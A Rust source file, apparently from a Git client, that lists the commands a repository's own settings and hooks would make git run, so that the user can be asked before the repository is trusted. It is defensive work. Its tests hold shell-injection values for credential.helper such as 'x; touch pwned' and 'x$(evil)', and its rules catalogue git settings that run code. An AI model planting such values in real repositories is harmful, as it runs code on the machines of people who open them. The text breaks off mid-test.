//! Which repositories may run their own commands. A repository's own settings
//! (`.git/config`, the files it includes) and its hooks (`.git/hooks`) can name programs that git
//! runs while it only reads: a `.gitattributes` filter runs on `git status`, `core.fsmonitor` on
//! every command that looks at the working tree, `post-index-change` whenever git refreshes the
//! index. With `git` in a terminal that happens when the user types a command; CtrlGit reads a
//! repository as soon as it opens it, and again on every refresh. So a repository downloaded as
//! an archive, or copied from someone else, could run anything just by being opened.
//!
//! [`commands_run_by`] lists those commands without running any (`git config --list` runs
//! nothing). The app opens a repository that has some only once the user said to trust it
//! (`ctrlgit.security.trustedRepositories`, by [`trust_key`], so the worktrees of a repository
//! share its answer). Repositories without such commands, the common case, open directly.
//!
//! Counted with them, because git then works or connects where the repository chose: a
//! `core.worktree` that takes git's working tree out of the folder opened (git checks files out
//! and deletes them there), and a remote URL or URL rewrite that reads as an option.
//!
//! Not counted, because they are the user's own or well known: the user's global and system
//! settings; the Git LFS filters and hooks exactly as `git lfs install` writes them; a hook
//! identical to the one in the user's `init.templateDir`; a credential helper that is a plain
//! name (git runs `git credential-<name>` from the PATH; any other line, git runs with the
//! shell).

use std::path::{Path, PathBuf};

/// A command a repository would have git run: where it is set, and what it runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RepoCommand {
    /// `core.fsmonitor`, `filter.evil.clean`, `hook post-index-change`, ...
    pub source: String,
    /// The command, or the hook's file.
    pub command: String,
}

/// The name a repository is trusted under: its shared Git folder (`.git`, the same for all its
/// linked worktrees), canonical. When its worktrees have settings of their own
/// (`config.worktree`, of the main one or of a linked one), what the question listed in one is
/// not what the other runs (code review 2026-11-25, C1): then a linked worktree is trusted on
/// its own, under its own Git folder. `None` when `root` is not a working tree.
pub fn trust_key(root: &str) -> Option<String> {
    let dirs = crate::git::gitdir::resolve_git_dirs(Path::new(root))?;
    let linked = dirs.git_dir != dirs.common_dir;
    let per_worktree = has_settings(&dirs.git_dir.join("config.worktree"))
        || has_settings(&dirs.common_dir.join("config.worktree"));
    let key = if linked && per_worktree {
        dunce_canonical(&dirs.git_dir)
    } else {
        dunce_canonical(&dirs.common_dir)
    };
    Some(key.to_string_lossy().into_owned())
}

/// The name what was found of the commands of the working tree at `root` is kept under for the
/// session: its own Git folder, canonical (each worktree has settings of its own). `None` when
/// `root` is not a working tree.
pub fn check_key(root: &str) -> Option<String> {
    let dirs = crate::git::gitdir::resolve_git_dirs(Path::new(root))?;
    Some(
        dunce_canonical(&dirs.git_dir)
            .to_string_lossy()
            .into_owned(),
    )
}

/// Whether `key` (a [`trust_key`]) is among the trusted ones.
pub fn is_trusted(trusted: &[String], key: &str) -> bool {
    trusted.iter().any(|t| same_path(t, key))
}

/// The commands the repository at `root` would have git run, from its own settings and hooks.
/// Empty for an ordinary repository. Runs nothing: one `git config --list`, and a look at the
/// hooks folder.
///
/// The submodules checked out in it count too, at any depth: git runs in them while CtrlGit only
/// reads the repository (the state of a submodule moved off its recorded commit is read with a
/// `git status` inside it), with their own settings and hooks.
pub fn commands_run_by(root: &str) -> Vec<RepoCommand> {
    let mut found = Vec::new();
    collect_commands(Path::new(root), Path::new(root), 0, &mut found);
    found
}

/// How deep submodules of submodules are looked into.
const MAX_SUBMODULE_DEPTH: usize = 8;

/// The commands of the repository at `dir` into `found`, then those of its submodules; `top` is
/// the repository opened, whose relative paths the sources show.
fn collect_commands(top: &Path, dir: &Path, depth: usize, found: &mut Vec<RepoCommand>) {
    let shown = dir
        .strip_prefix(top)
        .ok()
        .filter(|rest| !rest.as_os_str().is_empty())
        .map(|rest| format!("submodule {}: ", rest.to_string_lossy().replace('\\', "/")));
    let named = |source: String| match &shown {
        Some(prefix) => format!("{prefix}{source}"),
        None => source,
    };
    // The Git folder named, never found by looking up from `dir`: git would go on to a
    // repository holding it (the one opened) when it refuses this one (its folders not
    // readable, as an archive can leave them), and would skip it when its owner is another user
    // (`safe.directory`), listing settings that are not its own.
    // Without Windows' `\\?\` prefix, which git may not take.
    let dirs = crate::git::gitdir::resolve_git_dirs(dir);
    // A `commondir` there but not read (over 1 MiB, not UTF-8, a FIFO): the settings and hooks
    // git uses are in the folder it names, which is not known, and every git started here reads
    // it, waiting for good on a FIFO. Not read is not safe, and no git runs (U1, and the
    // counter-review of phase 5b).
    if dirs.as_ref().is_some_and(|d| {
        d.common_dir == d.git_dir && crate::git::gitdir::common_dir_unread(&d.git_dir)
    }) {
        let unread = "(could not be read: its commondir file is not one CtrlGit reads)";
        for source in ["settings", "hooks"] {
            found.push(RepoCommand {
                source: named(source.to_string()),
                command: unread.to_string(),
            });
        }
        return;
    }
    let git_dir = dirs.as_ref().map(|dirs| {
        format!(
            "--git-dir={}",
            crate::git::discover::simplify_verbatim_path(dirs.git_dir.clone()).display()
        )
    });
    let mut args: Vec<&str> = git_dir.iter().map(String::as_str).collect();
    args.extend(["config", "--list", "--show-scope", "--includes", "-z"]);
    let listing = crate::git::exec::git_exec_bytes(dir, &args);
    let listed = listing.is_ok();
    let entries = parse_scoped_listing(&listing.unwrap_or_default());
    // Not read is not safe (code review 2026-11-25, C1): git may skip a Git directory it cannot
    // use (`core.repositoryformatversion=1` with an unknown `extensions.*`), listing none of its
    // settings and still exiting 0, while the in-process reads open it and its filters run.
    let own_listed = entries.iter().any(|e| e.scope == "local");
    if !listed || (!own_listed && has_own_settings(dir)) {
        found.push(RepoCommand {
            source: named("settings".to_string()),
            command: "(could not be read)".to_string(),
        });
    }

    found.extend(
        entries
            .iter()
            .filter(|e| e.scope == "local" || e.scope == "worktree")
            .filter(|e| runs_a_command(&e.key, &e.value))
            .map(|e| RepoCommand {
                source: named(e.key.clone()),
                command: e.value.clone(),
            }),
    );
    if let Some(elsewhere) = working_tree_elsewhere(dir, &entries) {
        found.push(RepoCommand {
            source: named(elsewhere.source),
            ..elsewhere
        });
    }
    found.extend(
        hooks_set_off_here(&entries)
            .into_iter()
            .map(|hook| RepoCommand {
                source: named(hook.source),
                ..hook
            }),
    );

    // Hooks: those of the repository's own folder, unless a hooks path is set (the user's own
    // when global; already listed above when the repository sets it).
    let hooks_path_set = entries
        .iter()
        .any(|e| e.key.eq_ignore_ascii_case("core.hookspath") && !e.value.trim().is_empty());
    if !hooks_path_set && let Some(dirs) = dirs {
        let template_hooks = entries
            .iter()
            .rev()
            .find(|e| e.key.eq_ignore_ascii_case("init.templatedir"))
            .map(|e| crate::ssh::expand_home(&e.value).join("hooks"))
            .or_else(|| {
                std::env::var_os("GIT_TEMPLATE_DIR").map(|d| PathBuf::from(d).join("hooks"))
            });
        found.extend(
            hooks_in(
                top,
                &dirs.common_dir.join("hooks"),
                template_hooks.as_deref(),
            )
            .into_iter()
            .map(|hook| RepoCommand {
                source: named(hook.source),
                ..hook
            }),
        );
    }

    if depth >= MAX_SUBMODULE_DEPTH {
        return;
    }
    let subs: Vec<PathBuf> = submodule_paths(dir)
        .into_iter()
        // Inside this working tree (a path from `.gitmodules` is the repository's to choose),
        // and checked out: its `.git` is there.
        .filter(|path| {
            !Path::new(path).components().any(|part| {
                matches!(
                    part,
                    std::path::Component::ParentDir
                        | std::path::Component::RootDir
                        | std::path::Component::Prefix(_)
                )
            })
        })
        .map(|path| dir.join(path))
        .filter(|sub| sub.join(".git").exists())
        .collect();
    // A few at a time: each costs a git process, slow to start where an antivirus looks at it.
    for group in subs.chunks(SUBMODULES_AT_ONCE) {
        let results: Vec<Vec<RepoCommand>> = std::thread::scope(|scope| {
            let handles: Vec<_> = group
                .iter()
                .map(|sub| {
                    scope.spawn(move || {
                        let mut of_sub = Vec::new();
                        collect_commands(top, sub, depth + 1, &mut of_sub);
                        of_sub
                    })
                })
                .collect();
            handles
                .into_iter()
                .zip(group)
                .map(|(handle, sub)| {
                    // Not read is not safe: the user is asked.
                    handle.join().unwrap_or_else(|_| {
                        vec![RepoCommand {
                            source: "submodule".to_string(),
                            command: format!("{} (its settings could not be read)", sub.display()),
                        }]
                    })
                })
                .collect()
        });
        found.extend(results.into_iter().flatten());
    }
}

/// The repository's own `core.worktree` (its settings, a worktree's `config.worktree`), when it
/// takes git's working tree out of `dir`, the folder opened (code review 2026-11-26, C3): git
/// then checks the branch's files out there (a login script in the user's home) and a discard
/// deletes files there, while CtrlGit shows `dir`. Relative to the Git folder, as git reads it
/// (git changes into the Git folder, then into the value). Every value of its own counts, not
/// only the last: git reads `core.worktree` from the settings file itself, not from the files
/// it includes, so the last value of the listing may not be git's. A linked worktree takes it
/// only from its `config.worktree` (git leaves the shared one's out there). The one git writes
/// for a submodule (`../../../<path>` in `.git/modules/<name>/config`) leads back to `dir`, and
/// is not counted. A value that leads nowhere is counted too: not read is not safe.
fn working_tree_elsewhere(dir: &Path, entries: &[Entry]) -> Option<RepoCommand> {
    let dirs = crate::git::gitdir::resolve_git_dirs(dir)?;
    let linked = dirs.git_dir != dirs.common_dir;
    let opened = std::fs::canonicalize(dir).ok()?;
    entries
        .iter()
        .filter(|e| e.scope == "worktree" || (e.scope == "local" && !linked))
        .filter(|e| e.key.eq_ignore_ascii_case("core.worktree") && !e.value.is_empty())
        .find_map(|entry| {
            let set = PathBuf::from(&entry.value);
            let set = if set.is_absolute() {
                set
            } else {
                dirs.git_dir.join(set)
            };
            let reached = std::fs::canonicalize(&set).ok();
            if reached.as_deref() == Some(opened.as_path()) {
                return None;
            }
            let shown = reached.map_or_else(|| set.clone(), |path| dunce_canonical(&path));
            Some(RepoCommand {
                source: entry.key.clone(),
                command: format!(
                    "{} (Git checks this repository's files out and discards them in {}, not in the folder opened)",
                    entry.value,
                    shown.display()
                ),
            })
        })
}

/// Whether the repository at `dir` has a settings file of its own with a setting in it.
/// One file read.
fn has_own_settings(dir: &Path) -> bool {
    crate::git::gitdir::resolve_git_dirs(dir)
        .is_some_and(|dirs| has_settings(&dirs.common_dir.join("config")))
}

/// Whether the settings file at `path` sets anything: a line that is not blank, a comment or a
/// section header alone.
fn has_settings(path: &Path) -> bool {
    std::fs::read(path).is_ok_and(|bytes| {
        String::from_utf8_lossy(&bytes).lines().any(|line| {
            let line = line.trim();
            let after_section = match line.strip_prefix('[') {
                Some(rest) => rest.split_once(']').map_or("", |(_, after)| after.trim()),
                None => line,
            };
            !after_section.is_empty()
                && !after_section.starts_with('#')
                && !after_section.starts_with(';')
        })
    })
}

/// How many submodules [`collect_commands`] reads at the same time.
const SUBMODULES_AT_ONCE: usize = 8;

/// The paths of the submodules `.gitmodules` lists in the working tree at `dir`. Runs nothing
/// of the repository's: `git config --file` reads one file.
fn submodule_paths(dir: &Path) -> Vec<String> {
    if !dir.join(".gitmodules").is_file() {
        return Vec::new();
    }
    let listing = crate::git::exec::git_exec_bytes(
        dir,
        &[
            "config",
            "--file",
            ".gitmodules",
            "-z",
            "--get-regexp",
            r"^submodule\..*\.path$",
        ],
    )
    .unwrap_or_default();
    String::from_utf8_lossy(&listing)
        .split('\0')
        .filter_map(|item| item.split_once('\n').map(|(_, path)| path.to_string()))
        .filter(|path| !path.is_empty())
        .collect()
}

#[derive(Clone)]
struct Entry {
    scope: String,
    key: String,
    value: String,
    /// Written without `=` (`[hook "x"] enabled`): true for git, unlike an empty value.
    bare: bool,
}

/// `git config --list --show-scope -z`: `scope NUL key LF value NUL`, or `scope NUL key NUL`
/// for a key without a value.
fn parse_scoped_listing(bytes: &[u8]) -> Vec<Entry> {
    let text = String::from_utf8_lossy(bytes);
    let mut parts = text.split('\0');
    let mut entries = Vec::new();
    while let (Some(scope), Some(item)) = (parts.next(), parts.next()) {
        if scope.is_empty() {
            break;
        }
        let (key, value, bare) = match item.split_once('\n') {
            Some((key, value)) => (key, value, false),
            None => (item, "", true),
        };
        entries.push(Entry {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
            bare,
        });
    }
    entries
}

/// The hooks set in the settings whose command is not the repository's (the user's global
/// settings, the system's) but that the repository sets off (code review 2026-11-25, phase 1,
/// left open; Matteo's choice of 2026-11-26): by an event of its own (`hook.<name>.event`,
/// named by that key), or by turning on again what the user's settings turn off — the hook
/// (`hook.<name>.enabled=true` over their `false`) or, with Git 2.56, its event
/// (`hook.<event>.enabled=true`), named by the key that turns it on (code review 2026-11-26,
/// B12). A command the repository sets itself is listed as `hook.<name>.command` already. As
/// git reads them: the command is the last value (none, or an empty one, runs nothing); an
/// empty `event` clears the events listed before it; the last `hook.<name>.enabled` that is
/// false turns the hook off.
fn hooks_set_off_here(entries: &[Entry]) -> Vec<RepoCommand> {
    // `hook.<name>.event`: the section and the key are lower case in git's listing, the name
    // as written.
    let hook_name = |key: &str, field: &str| -> Option<String> {
        let rest = key.strip_prefix("hook.")?;
        let name = rest.strip_suffix(field)?.strip_suffix('.')?;
        (!name.is_empty()).then(|| name.to_string())
    };
    let own = |e: &Entry| e.scope == "local" || e.scope == "worktree";
    let named = |name: &str, field: &str| -> Vec<&Entry> {
        entries
            .iter()
            .filter(|e| hook_name(&e.key, field).as_deref() == Some(name))
            .collect()
    };
    // The repository's own `hook.<name>.enabled` that turns on what the user's settings turn
    // off: the last one is its own and on, the last of the others is off.
    let turned_on_here = |name: &str| -> Option<&Entry> {
        let enabled = named(name, "enabled");
        enabled.last().copied().filter(|last| {
            own(last)
                && !is_false(last)
                && enabled
                    .iter()
                    .rev()
                    .find(|e| !own(e))
                    .is_some_and(|theirs| is_false(theirs))
        })
    };
    let mut names: Vec<String> = Vec::new();
    for entry in entries {
        if let Some(name) = hook_name(&entry.key, "command")
            && !names.contains(&name)
        {
            names.push(name);
        }
    }
    let mut found: Vec<RepoCommand> = Vec::new();
    for name in names {
        let Some(command) = named(&name, "command").last().copied() else {
            continue;
        };
        if own(command) || command.value.trim().is_empty() {
            continue;
        }
        // The events git keeps: an empty value clears those before it.
        let mut events: Vec<&Entry> = Vec::new();
        for event in named(&name, "event") {
            if event.value.trim().is_empty() {
                events.clear();
            } else {
                events.push(event);
            }
        }
        if events.is_empty()
            || named(&name, "enabled")
                .last()
                .is_some_and(|last| is_false(last))
        {
            continue;
        }
        let set_off_by = events
            .iter()
            .copied()
            .find(|e| own(e))
            .or_else(|| turned_on_here(&name))
            .or_else(|| {
                events
                    .iter()
                    .find_map(|event| turned_on_here(event.value.trim()))
            });
        if let Some(set_off_by) = set_off_by {
            found.push(RepoCommand {
                source: set_off_by.key.clone(),
                command: command.value.clone(),
            });
        }
    }
    found
}

/// Whether git reads the boolean setting `entry` as false: `false`, `no`, `off`, an empty value
/// (`key =`, unlike `key` alone), or a number that is zero in any base, with or without a unit
/// (`0`, `0x0`, `00`, `0k`).
fn is_false(entry: &Entry) -> bool {
    if entry.bare {
        return false;
    }
    let value = entry.value.to_ascii_lowercase();
    if matches!(value.as_str(), "false" | "no" | "off" | "") {
        return true;
    }
    let number = value.trim_start();
    let number = number.strip_prefix(['-', '+']).unwrap_or(number);
    let (digits, unit) = match number.strip_prefix("0x") {
        Some(hex) => hex.split_at(
            hex.find(|c: char| !c.is_ascii_hexdigit())
                .unwrap_or(hex.len()),
        ),
        None => number.split_at(
            number
                .find(|c: char| !c.is_ascii_digit())
                .unwrap_or(number.len()),
        ),
    };
    !digits.is_empty() && digits.bytes().all(|b| b == b'0') && matches!(unit, "" | "k" | "m" | "g")
}

/// Whether git runs `value` as a command for the setting `key` (`section.name` or
/// `section.subsection.name`; sections and names are case-insensitive, subsections not).
fn runs_a_command(key: &str, value: &str) -> bool {
    let as_written = value;
    let value = value.trim();
    let lower = key.to_ascii_lowercase();
    let section = lower.split('.').next().unwrap_or("");
    let name = lower.rsplit('.').next().unwrap_or("");
    let has_subsection = lower.matches('.').count() >= 2;
    let subsection = if has_subsection {
        &key[section.len() + 1..key.len() - name.len() - 1]
    } else {
        ""
    };
    if value.is_empty() {
        return false;
    }
    match (section, has_subsection, name) {
        ("core", false, "fsmonitor") => !is_bool(value),
        (
            "core",
            false,
            "sshcommand"
            | "pager"
            | "editor"
            | "askpass"
            | "gitproxy"
            | "hookspath"
            | "alternaterefscommand",
        ) => true,
        ("sequence", false, "editor") => true,
        ("diff", false, "external") => true,
        ("diff", true, "textconv" | "command") => true,
        ("merge", true, "driver") => true,
        // `path` replaces the program of a tool the user chose (`mergetool.meld.path`).
        ("mergetool" | "difftool", true, "cmd" | "path") => true,
        // A tool named by a path: git sources that file (`git difftool`, `git mergetool`).
        ("diff" | "merge", false, "tool" | "guitool") => !crate::difftool::is_tool_name(value),
        ("filter", true, "clean" | "smudge" | "process") => {
            !(subsection == "lfs" && is_lfs_filter(name, value))
        }
        // Git LFS runs them itself: an extension's `clean` and `smudge` around its own filter
        // (`lfs.extension.<name>.clean`, so on `git status` too), a transfer agent's `path`.
        ("lfs", true, "clean" | "smudge" | "path") => true,
        ("gpg", _, "program" | "defaultkeycommand") => true,
        ("interactive", false, "difffilter") => true,
        ("trailer", true, "command" | "cmd") => true,
        ("remote", true, "uploadpack" | "receivepack") => true,
        // A remote named like an option (`[remote "--upload-pack=…"]`) runs its value as a
        // command wherever its name reaches git's command line.
        ("remote", true, _) if subsection.starts_with('-') => true,
        // The remote a push goes to, named like an option: `git push <value>` runs
        // `--receive-pack=<command>`.
        ("remote", false, "pushdefault") | ("branch", true, "pushremote" | "remote") => {
            value.starts_with('-')
        }
        ("submodule", true, "update") => value.starts_with('!'),
        // A hook set in the settings (`hook.<name>.command`, with `hook.<name>.event`): git
        // runs it as it runs a hook's file, `post-index-change` on `git status` included.
        ("hook", true, "command") => true,
        // git runs a helper's line with the shell (`git credential-<line>`, `!<line>`, a path):
        // only a plain name is the program of that name (code review 2026-11-26, C2).
        ("credential", _, "helper") => !is_plain_credential_helper(as_written),
        // git runs `git credential-<name>` for a helper, `git remote-<name>` for a URL
        // `<name>::…`, and a hook or a filter may run `git lfs`: when there is no such program,
        // git runs the alias of that name, the repository's own included.
        ("alias", _, _)
            if ["alias.credential-", "alias.remote-"]
                .iter()
                .any(|prefix| lower.starts_with(prefix))
                || lower == "alias.lfs"
                || lower.starts_with("alias.lfs.") =>
        {
            true
        }
        // A URL that reads as an option once its spaces are gone: wherever it reaches a command
        // line (a fetch of the push URL after a refused push did), it is `--upload-pack=<command>`
        // (code review 2026-11-26, C1). git itself refuses one that starts with `-`.
        ("remote", true, "url" | "pushurl") => value.starts_with('-'),
        // `url.<base>.insteadOf = <prefix>`: URLs starting with the prefix become the base.
        ("url", true, "insteadof" | "pushinsteadof") => {
            value.starts_with('-') || subsection.trim_start().starts_with('-')
        }
        // The `ext::` transport runs its URL as a command.
        ("protocol", _, "allow") => {
            (subsection.eq_ignore_ascii_case("ext") || !has_subsection)
                && value.eq_ignore_ascii_case("always")
        }
        _ => false,
    }
}

/// Whether git runs the credential helper `line` as the program `git credential-<name>` and
/// nothing else: a name of letters, digits, `.`, `_` and `-`, exactly as written. Only
/// `cache --timeout=<seconds>` is taken with an option: `store --file=<file>` and
/// `cache --socket=<file>` keep the credentials in a file the repository chose.
fn is_plain_credential_helper(line: &str) -> bool {
    let plain = |word: &str| {
        !word.is_empty()
            && word
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
    };
    if plain(line) {
        return true;
    }
    line.strip_prefix("cache --timeout=")
        .is_some_and(|seconds| !seconds.is_empty() && seconds.bytes().all(|b| b.is_ascii_digit()))
}

fn is_bool(value: &str) -> bool {
    matches!(
        value.to_ascii_lowercase().as_str(),
        "true" | "false" | "yes" | "no" | "on" | "off" | "1" | "0"
    )
}

/// The Git LFS filter as `git lfs install` writes it.
fn is_lfs_filter(name: &str, value: &str) -> bool {
    let value = value.split_whitespace().collect::<Vec<_>>().join(" ");
    match name {
        "clean" => value == "git-lfs clean -- %f",
        "smudge" => value == "git-lfs smudge -- %f" || value == "git-lfs smudge --skip -- %f",
        "process" => value == "git-lfs filter-process" || value == "git-lfs filter-process --skip",
        _ => false,
    }
}

/// The hooks git runs, by name (githooks(5)). A file with another name in the hooks folder (a
/// `pre-commit.bak`, a `README`, husky 4's `husky.sh`) is never run by git.
pub(crate) const HOOK_NAMES: &[&str] = &[
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-prepare-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "post-index-change",
];

/// Whether git runs the file `name` of the hooks folder: a hook's name, or on Windows also that
/// name with `.exe`, which Git for Windows tries when the plain name is missing.
pub(crate) fn is_hook_name(name: &str) -> bool {
    let name = if cfg!(windows) {
        name.strip_suffix(".exe").unwrap_or(name)
    } else {
        name
    };
    HOOK_NAMES.contains(&name)
}

/// The hooks in `dir` git would run: files with a hook's name (executable ones, on Unix),
/// leaving out Git LFS's and those identical to the user's template.
fn hooks_in(root: &Path, dir: &Path, template: Option<&Path>) -> Vec<RepoCommand> {
    let Ok(read) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut hooks: Vec<RepoCommand> = read
        .flatten()
        .filter(|entry| {
            entry
                .file_type()
                .is_ok_and(|t| t.is_file() || t.is_symlink())
        })
        .filter_map(|entry| {
            let name = entry.file_name().to_string_lossy().into_owned();
            if !is_hook_name(&name) {
                return None;
            }
            let path = entry.path();
            if !is_executable(&path) {
                return None;
            }
            let content = std::fs::read(&path).unwrap_or_default();
            if is_lfs_hook(&name, &content) {
                return None;
            }
            if template.is_some_and(|t| std::fs::read(t.join(&name)).is_ok_and(|c| c == content)) {
                return None;
            }
            // `.git/hooks/<name>`, short, when the folder is in the working tree.
            let shown = path.strip_prefix(root).unwrap_or(&path);
            Some(RepoCommand {
                source: format!("hook {name}"),
                command: shown.display().to_string(),
            })
        })
        .collect();
    hooks.sort_by(|a, b| a.source.cmp(&b.source));
    hooks
}

#[cfg(unix)]
pub(crate) fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).is_ok_and(|m| m.permissions().mode() & 0o111 != 0)
}

#[cfg(not(unix))]
pub(crate) fn is_executable(_path: &Path) -> bool {
    true
}

/// The hook `name` as `git lfs install` writes it: a shebang and comments, the check that
/// `git-lfs` is installed exactly as Git LFS writes it ([`is_lfs_guard`]), and
/// `git lfs <name> "$@"`. Anything else on any line — a command after the check's `||`, another
/// `git lfs` command — is a hook of its own.
fn is_lfs_hook(name: &str, content: &[u8]) -> bool {
    let Ok(text) = std::str::from_utf8(content) else {
        return false;
    };
    let name = name.strip_suffix(".exe").unwrap_or(name);
    if !matches!(
        name,
        "pre-push" | "post-checkout" | "post-commit" | "post-merge"
    ) {
        return false;
    }
    let run = format!("git lfs {name} \"$@\"");
    let mut runs_lfs = false;
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') || is_lfs_guard(line) {
            continue;
        }
        if line == run {
            runs_lfs = true;
            continue;
        }
        return false;
    }
    runs_lfs
}

/// The line of a Git LFS hook that stops when `git-lfs` is missing, as Git LFS 2 (`echo`) and 3
/// (`printf`) write it: `command -v git-lfs >/dev/null 2>&1 || { <message>; exit 2; }`, the
/// message a plain double-quoted text, with nothing the shell would run (`$`, `` ` ``).
fn is_lfs_guard(line: &str) -> bool {
    let Some(message) = line
        .strip_prefix("command -v git-lfs >/dev/null 2>&1 || { ")
        .and_then(|rest| rest.strip_suffix("; exit 2; }"))
    else {
        return false;
    };
    // Quoted with `'`, as some write it by hand: all literal.
    if let Some(text) = message
        .strip_prefix("echo >&2 '")
        .and_then(|rest| rest.strip_suffix('\''))
    {
        return !text.contains('\'');
    }
    let Some(text) = message
        .strip_prefix("echo >&2 \"")
        .or_else(|| message.strip_prefix("printf >&2 \"\\n%s\\n\\n\" \""))
        .and_then(|rest| rest.strip_suffix('"'))
    else {
        return false;
    };
    !text.contains(['"', '$', '`'])
}

/// `path` canonical, without Windows' `\\?\` prefix.
fn dunce_canonical(path: &Path) -> PathBuf {
    let canonical = std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
    let text = canonical.to_string_lossy();
    match text.strip_prefix(r"\\?\") {
        Some(rest) if !rest.starts_with("UNC") => PathBuf::from(rest),
        _ => canonical,
    }
}

fn same_path(a: &str, b: &str) -> bool {
    if cfg!(any(windows, target_os = "macos")) {
        a.eq_ignore_ascii_case(b)
    } else {
        a == b
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_hook_event_set_here_for_a_command_set_elsewhere_counts() {
        let entry = |scope: &str, key: &str, value: &str| Entry {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
            bare: false,
        };
        let listed = |entries: &[Entry]| -> Vec<(String, String)> {
            hooks_set_off_here(entries)
                .into_iter()
                .map(|c| (c.source, c.command))
                .collect()
        };
        // The user's command, set off by this repository's event.
        assert_eq!(
            listed(&[
                entry("global", "hook.Lint.command", "npx lint"),
                entry("local", "hook.Lint.event", "pre-commit"),
                entry("local", "hook.Lint.event", "pre-push"),
            ]),
            [("hook.Lint.event".to_string(), "npx lint".to_string())]
        );
        // Set off in a worktree's own settings, by the system's command.
        assert_eq!(
            listed(&[
                entry("system", "hook.x.command", "run-x"),
                entry("worktree", "hook.x.event", "post-index-change"),
            ]),
            [("hook.x.event".to_string(), "run-x".to_string())]
        );
        // Listed as the repository's own command already; its event set by the user; another
        // name (subsections are case-sensitive); no command, or an empty one, runs nothing.
        for entries in [
            vec![
                entry("global", "hook.l.command", "user"),
                entry("local", "hook.l.command", "own"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.event", "pre-commit"),
            ],
            vec![
                entry("global", "hook.L.command", "user"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            vec![entry("local", "hook.l.event", "pre-commit")],
            vec![
                entry("global", "hook.l.command", ""),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            // An empty event clears the ones before it; the hook turned off.
            vec![
                entry("global", "hook.l.command", "user"),
                entry("local", "hook.l.event", "pre-commit"),
                entry("local", "hook.l.event", ""),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.enabled", "false"),
                entry("local", "hook.l.event", "pre-commit"),
            ],
            // Turned on here, but never turned off by the user (it runs anyway), or turned off
            // again after; turned on here with no event to run on.
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.event", "pre-commit"),
                entry("local", "hook.l.enabled", "true"),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.event", "pre-commit"),
                entry("global", "hook.l.enabled", "false"),
                entry("local", "hook.l.enabled", "true"),
                entry("worktree", "hook.l.enabled", "false"),
            ],
            vec![
                entry("global", "hook.l.command", "user"),
                entry("global", "hook.l.enabled", "false"),
                entry("local", "hook.l.enabled", "true"),
            ],
        ] {
            assert!(listed(&entries).is_empty(), "{:?}", listed(&entries));
        }
        // The user's hook, turned off in their settings, turned on again here (code review
        // 2026-11-26, B12): named by the key that turns it on.
        assert_eq!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.event", "pre-commit"),
                entry("global", "hook.lint.enabled", "false"),
                entry("local", "hook.lint.enabled", "yes"),
            ]),
            [("hook.lint.enabled".to_string(), "npx lint".to_string())]
        );
        // Turned off by the user with a value git reads as false; turned on here by `enabled`
        // alone, which git reads as true.
        let mut on_alone = entry("local", "hook.lint.enabled", "");
        on_alone.bare = true;
        for off in ["0x0", "00", "0k", "", "No", "OFF"] {
            assert_eq!(
                listed(&[
                    entry("global", "hook.lint.command", "npx lint"),
                    entry("global", "hook.lint.event", "pre-commit"),
                    entry("global", "hook.lint.enabled", off),
                    on_alone.clone(),
                ]),
                [("hook.lint.enabled".to_string(), "npx lint".to_string())],
                "{off:?}"
            );
        }
        // Git 2.56: the user turns the event off (`hook.<event>.enabled`), the repository on.
        assert_eq!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.event", "pre-commit"),
                entry("global", "hook.pre-commit.enabled", "false"),
                entry("local", "hook.pre-commit.enabled", "true"),
            ]),
            [(
                "hook.pre-commit.enabled".to_string(),
                "npx lint".to_string()
            )]
        );
        // Turned on for another event than the hook's: nothing of it runs.
        assert!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.event", "pre-commit"),
                entry("global", "hook.pre-push.enabled", "false"),
                entry("local", "hook.pre-push.enabled", "true"),
            ])
            .is_empty()
        );
        // With an event of its own too: named by the event, once.
        assert_eq!(
            listed(&[
                entry("global", "hook.lint.command", "npx lint"),
                entry("global", "hook.lint.enabled", "false"),
                entry("local", "hook.lint.enabled", "true"),
                entry("local", "hook.lint.event", "pre-push"),
            ]),
            [("hook.lint.event".to_string(), "npx lint".to_string())]
        );
    }

    #[test]
    fn a_credential_helper_counts_unless_it_is_a_plain_name() {
        // git runs the line with the shell (code review 2026-11-26, C2); `store` and `cache`
        // keep the credentials in a file the repository chose.
        for value in [
            "x; touch pwned",
            "x && evil",
            "x$(evil)",
            "x `evil`",
            "x|evil",
            "store --file=.git-credentials",
            "store --file /tmp/creds",
            "cache --socket=/tmp/s",
            "cache --timeout=1 --socket=/tmp/s",
            "manager --any",
            " store",
            "!f() { echo; }; f",
            "/usr/local/bin/helper",
        ] {
            assert!(runs_a_command("credential.helper", value), "{value}");
            assert!(
                runs_a_command("credential.https://h.example.helper", value),
                "{value}"
            );
        }
        for value in [
            "store",
            "cache",
            "cache --timeout=3600",
            "manager",
            "manager-core",
            "osxkeychain",
            "libsecret",
